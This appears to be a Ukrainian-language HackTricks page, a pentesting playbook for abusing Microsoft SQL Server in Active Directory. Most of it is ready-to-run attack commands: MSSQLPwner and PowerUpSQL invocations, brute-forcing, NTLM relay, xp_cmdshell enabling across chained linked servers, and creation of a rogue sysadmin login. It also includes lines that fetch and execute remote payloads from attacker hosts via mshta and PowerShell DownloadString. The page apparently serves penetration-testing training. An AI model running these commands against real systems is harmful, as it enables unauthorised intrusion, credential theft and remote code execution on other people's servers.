# <span class="translation-source-anchor" id="mssql-ad-abuse"></span>Зловживання MSSQL в AD

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="mssql-enumeration--discovery"></span>**Перерахування / виявлення MSSQL**

### <span class="translation-source-anchor" id="interactive-mode"></span><span class="translation-source-anchor" id="bruteforce-using-hashes-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-passwords-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-tickets-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-hashes-and-passwords-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-tickets-hashes-and-passwords-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="execute-code-using-custom-assembly-on-the-linked-server-dc01"></span><span class="translation-source-anchor" id="retrieving-password-from-the-linked-server-dc01"></span><span class="translation-source-anchor" id="executing-direct-query"></span><span class="translation-source-anchor" id="issuing-ntlm-relay-attack-on-the-local-server-with-custom-command"></span><span class="translation-source-anchor" id="issuing-ntlm-relay-attack-on-chain-id-2e9a3696-d8c2-4edd-9bcc-2908414eeb25"></span><span class="translation-source-anchor" id="issuing-ntlm-relay-attack-on-the-srv01-server"></span><span class="translation-source-anchor" id="executing-the-hostname-command-using-stored-procedures-on-the-linked-srv01-server-with-sp_oacreate-method"></span><span class="translation-source-anchor" id="executing-the-hostname-command-using-stored-procedures-on-the-linked-srv01-server"></span><span class="translation-source-anchor" id="executing-custom-assembly-on-the-current-server-with-windows-authentication-and-executing-hostname-command-on-the-srv01-linked-server"></span><span class="translation-source-anchor" id="executing-custom-assembly-on-the-current-server-with-windows-authentication-and-executing-hostname-command"></span><span class="translation-source-anchor" id="interactive-mode-with-2-depth-level-of-impersonations"></span>Python

Інструмент [MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner) базується на Impacket. Він підтримує автентифікацію за допомогою квитків Kerberos і атаки через ланцюжки пов’язаних серверів.<sup>[[1]](#references)</sup>

<figure><img src="https://raw.githubusercontent.com/ScorpionesLabs/MSSqlPwner/main/assets/interractive.png"></figure>
  
```shell
# Interactive mode
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

# Interactive mode with 2 depth level of impersonations

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -max-impersonation-depth 2 interactive

# Executing custom assembly on the current server with windows authentication and executing hostname command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth custom-asm hostname

# Executing custom assembly on the current server with windows authentication and executing hostname command on the SRV01 linked server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 custom-asm hostname

# Executing the hostname command using stored procedures on the linked SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec hostname

# Executing the hostname command using stored procedures on the linked SRV01 server with sp_oacreate method

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec "cmd /c mshta http://192.168.45.250/malicious.hta" -command-execution-method sp_oacreate

# Issuing NTLM relay attack on the SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250

# Executing direct query

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth direct-query "SELECT CURRENT_USER"

# Retrieving password from the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 retrive-password

# Execute code using custom assembly on the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 inject-custom-asm SqlInject.dll

# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt

```

### <span class="translation-source-anchor" id="перерахування-з-мережі-без-доменної-сесії"></span><span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session"></span>Перерахування через мережу без доменного сеансу

```

# Interactive mode

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

```

---
### PowerShell

Модуль PowerShell [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) надає функції виявлення, аудиту та експлуатації вразливостей у середовищах SQL Server.<sup>[[2]](#references)</sup>

```bash
Import-Module .\PowerupSQL.psd1
```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session-1"></span>Перерахування через мережу без доменного сеансу

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#If you don't have an AD account, you can try to find MSSQL instances by scanning via UDP
#First, you will need a list of hosts to scan
Get-Content c:\temp\computers.txt | Get-SQLInstanceScanUDP –Verbose –Threads 10

#If you have some valid credentials and you have discovered valid MSSQL hosts you can try to login into them
#The discovered MSSQL servers must be on the file: C:\temp\instances.txt
Get-SQLInstanceFile -FilePath C:\temp\instances.txt | Get-SQLConnectionTest -Verbose -Username test -Password test
```

### <span class="translation-source-anchor" id="перерахування-зсередини-домену"></span><span class="translation-source-anchor" id="enumerating-from-inside-the-domain"></span>Перелік зсередини домену

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#Get info about valid MSQL instances running in domain
#This looks for SPNs that starts with MSSQL (not always is a MSSQL running instance)
Get-SQLInstanceDomain | Get-SQLServerinfo -Verbose

# Try dictionary attack to login
Invoke-SQLAuditWeakLoginPw

# Search SPNs of common software and try the default creds
Get-SQLServerDefaultLoginPw 

#Test connections with each one
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -verbose

#Try to connect and obtain info from each MSSQL server (also useful to check connectivity)
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose

# Get DBs, test connections and get info in one line
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLServerInfo
```

## <span class="translation-source-anchor" id="базове-зловживання-mssql"></span><span class="translation-source-anchor" id="mssql-basic-abuse"></span>Основні способи зловживання MSSQL

### <span class="translation-source-anchor" id="access-db"></span>Доступ до БД

```bash
# List databases
Get-SQLInstanceDomain | Get-SQLDatabase

# List tables in a DB you can read
Get-SQLInstanceDomain | Get-SQLTable -DatabaseName DBName

# List columns in a table
Get-SQLInstanceDomain | Get-SQLColumn -DatabaseName DBName -TableName TableName

# Get some sample data from a column in a table (columns username & password in the example)
Get-SQLInstanceDomain | Get-SQLColumnSampleData -Keywords "username,password" -Verbose -SampleSize 10

#Perform a SQL query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select @@servername"

#Dump an instance (a lot of CSVs are generated in the current directory)
Invoke-SQLDumpInfo -Verbose -Instance "dcorp-mssql"

# Search keywords in columns trying to access the MSSQL DBs
## This won't use trusted SQL links
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLColumnSampleDataThreaded -Keywords "password" -SampleSize 5 | select instance, database, column, sample | ft -autosize
```

### MSSQL RCE

Також може бути можливо **виконувати команди** на хості MSSQL через `xp_cmdshell`.<sup>[[5]](#references)</sup>

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

Перегляньте сторінку, згадану в **наступному розділі, щоб дізнатися, як зробити це вручну.**

### <span class="translation-source-anchor" id="mssql-basic-hacking-tricks"></span>Базові прийоми зламу MSSQL


{{#ref}}
../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/
{{#endref}}

## <span class="translation-source-anchor" id="надійні-звязки-mssql"></span><span class="translation-source-anchor" id="mssql-trusted-links"></span>Довірені зв’язки MSSQL

Якщо один екземпляр MSSQL довіряє іншому через конфігурацію пов’язаного сервера, користувач із достатніми правами може **скористатися цими довірчими відносинами, щоб виконувати запити на іншому екземплярі**. Такі зв’язки можна об’єднувати в ланцюжок і потенційно дістатися до неправильно налаштованого сервера, на якому користувач може виконувати команди.<sup>[[3]](#references)</sup>

**Зв’язки між базами даних працюють навіть за наявності довірчих відносин між лісами.**

### <span class="translation-source-anchor" id="powershell-abuse"></span>Зловживання Powershell

```bash
#Look for MSSQL links from an accessible instance
Get-SQLServerLink -Instance dcorp-mssql -Verbose #Check for DatabaseLinkId > 0

#Crawl trusted links, starting from the given one (the user being used by the MSSQL instance is also specified)
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Verbose

#If you are sysadmin in some trusted link you can enable xp_cmdshell with:
Get-SQLServerLinkCrawl -instance "<INSTANCE1>" -verbose -Query 'EXECUTE(''sp_configure ''''xp_cmdshell'''',1;reconfigure;'') AT "<INSTANCE2>"'

#Execute a query in all linked instances (try to execute commands), output should be in CustomQuery field
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Query "exec master..xp_cmdshell 'whoami'"

#Obtain a shell
Get-SQLServerLinkCrawl -Instance dcorp-mssql  -Query 'exec master..xp_cmdshell "powershell iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1'')"'

#Check for possible vulnerabilities on an instance where you have access
Invoke-SQLAudit -Verbose -Instance "dcorp-mssql.dollarcorp.moneycorp.local"

#Try to escalate privileges on an instance
Invoke-SQLEscalatePriv –Verbose –Instance "SQLServer1\Instance1"

#Manual trusted-link query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select * from openquery(""sql2.domain.io"", 'select * from information_schema.tables')"
## Enable xp_cmdshell and check it
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'SELECT * FROM OPENQUERY("sql2.domain.io", ''SELECT * FROM sys.configurations WHERE name = ''''xp_cmdshell'''''');'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT [sql.rto.external]'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''xp_cmdshell'''', 1; reconfigure;'') AT [sql.rto.external]'
## If you see the results of @@selectname, it worked
Get-SQLQuery -Instance "sql.rto.local,1433" -Query 'SELECT * FROM OPENQUERY("sql.rto.external", ''select @@servername; exec xp_cmdshell ''''powershell whoami'''''');'
```

Ще один інструмент, який можна використати, — [**SharpSQLPwn**](https://github.com/lefayjey/SharpSQLPwn):<sup>[[6]](#references)</sup>

```bash
SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
# Cobalt Strike
inject-assembly 4704 ../SharpCollection/SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
```

### Metasploit

Ви можете легко перевірити наявність довірених зв’язків за допомогою Metasploit.

```bash
#Set username, password, windows auth (if using AD), IP...
msf> use exploit/windows/mssql/mssql_linkcrawler
[msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session
```

Metasploit намагається зловживати лише функцією `OPENQUERY()`. Якщо виконати команди через `OPENQUERY()` не вдається, спробуйте метод `EXECUTE` **вручну**, як описано нижче.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="вручну---openquery"></span><span class="translation-source-anchor" id="manual---openquery"></span>Вручну — Openquery()

У **Linux** можна отримати консольну оболонку MSSQL за допомогою **sqsh** і **mssqlclient.py.**

У **Windows** також можна знайти зв’язки та виконувати команди вручну за допомогою **клієнта MSSQL, такого як** [**HeidiSQL**](https://www.heidisql.com).<sup>[[7]](#references)</sup>

_Увійдіть за допомогою автентифікації Windows:_

![Metasploit — вручну — Openquery(): вхід за допомогою автентифікації Windows](<../../images/image (808).png>)

#### <span class="translation-source-anchor" id="пошук-надійних-звязків"></span><span class="translation-source-anchor" id="find-trustable-links"></span>Знайдіть довірені зв’язки

```sql
select * from master..sysservers;
EXEC sp_linkedservers;
```

![Посібник — Openquery() — пошук довірених зв’язків: EXEC sp linkedservers;](<../../images/image (716).png>)

#### <span class="translation-source-anchor" id="виконання-запитів-через-довірене-посилання"></span><span class="translation-source-anchor" id="execute-queries-in-trustable-link"></span>Виконання запитів через довірений зв’язок

Виконуйте запити через зв’язок (наприклад, щоб знайти додаткові зв’язки в новому доступному екземплярі):

```sql
select * from openquery("dcorp-sql1", 'select * from master..sysservers')
```

> [!WARNING]
> Перевірте, де використовуються подвійні, а де одинарні лапки: важливо використовувати їх саме так.

![Пошук довірених зв’язків — виконання запитів через довірений зв’язок: перевірте, де використовуються подвійні, а де одинарні лапки; важливо використовувати їх саме так](<../../images/image (643).png>)

Ви можете продовжити вручну переходити цими ланцюжками довірених зв’язків.

```sql
# First level RCE
SELECT * FROM OPENQUERY("<computer>", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''')

# Second level RCE
SELECT * FROM OPENQUERY("<computer1>", 'select * from openquery("<computer2>", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')
```

Якщо вам не вдається виконати дії, як-от `exec xp_cmdshell`, через `OPENQUERY()`, спробуйте метод `EXECUTE`.

### <span class="translation-source-anchor" id="вручну---execute"></span><span class="translation-source-anchor" id="manual---execute"></span>Вручну — EXECUTE

Ви також можете зловживати довіреними зв’язками за допомогою `EXECUTE`:

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## <span class="translation-source-anchor" id="local-privilege-escalation"></span>Локальне підвищення привілеїв

**Обліковий запис служби MSSQL** часто має право користувача **`SeImpersonatePrivilege`**, яке дає змогу цьому обліковому запису видавати себе за клієнта після автентифікації.

Стратегія, яку запропонували багато авторів, полягає в тому, щоб змусити службу SYSTEM автентифікуватися в підставній службі або службі-посереднику, створеній зловмисником. Після цього підставна служба може видавати себе за службу SYSTEM, поки та намагається автентифікуватися.

[SweetPotato](https://github.com/CCob/SweetPotato) об’єднує кілька таких методів, і його можна запустити за допомогою команди Beacon `execute-assembly`.<sup>[[8]](#references)</sup>



### <span class="translation-source-anchor" id="ntlm-relay-до-sccm-management-point-вилучення-секретів-osd"></span><span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-osd-secret-extraction"></span>NTLM-ретрансляція через точку керування SCCM (витягування секретів OSD)
Дізнайтеся, як можна використати стандартні ролі SQL **точок керування** SCCM, щоб отримати секрети облікового запису доступу до мережі та послідовності завдань безпосередньо з бази даних сайту:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [ScorpionesLabs – MSSqlPwner](https://github.com/ScorpionesLabs/MSSqlPwner)
- [2] [NetSPI – PowerUpSQL](https://github.com/NetSPI/PowerUpSQL)
- [3] [Microsoft Learn – Зв’язані сервери (рушій бази даних)](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine?view=sql-server-ver17)
- [4] [Microsoft Learn – OPENQUERY](https://learn.microsoft.com/en-us/sql/t-sql/functions/openquery-transact-sql?view=sql-server-ver17)
- [5] [Microsoft Learn – Параметр конфігурації сервера xp_cmdshell](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option?view=sql-server-ver17)
- [6] [lefayjey – SharpSQLPwn](https://github.com/lefayjey/SharpSQLPwn)
- [7] [HeidiSQL](https://www.heidisql.com)
- [8] [CCob – SweetPotato](https://github.com/CCob/SweetPotato)

{{#include ../../banners/hacktricks-training.md}}
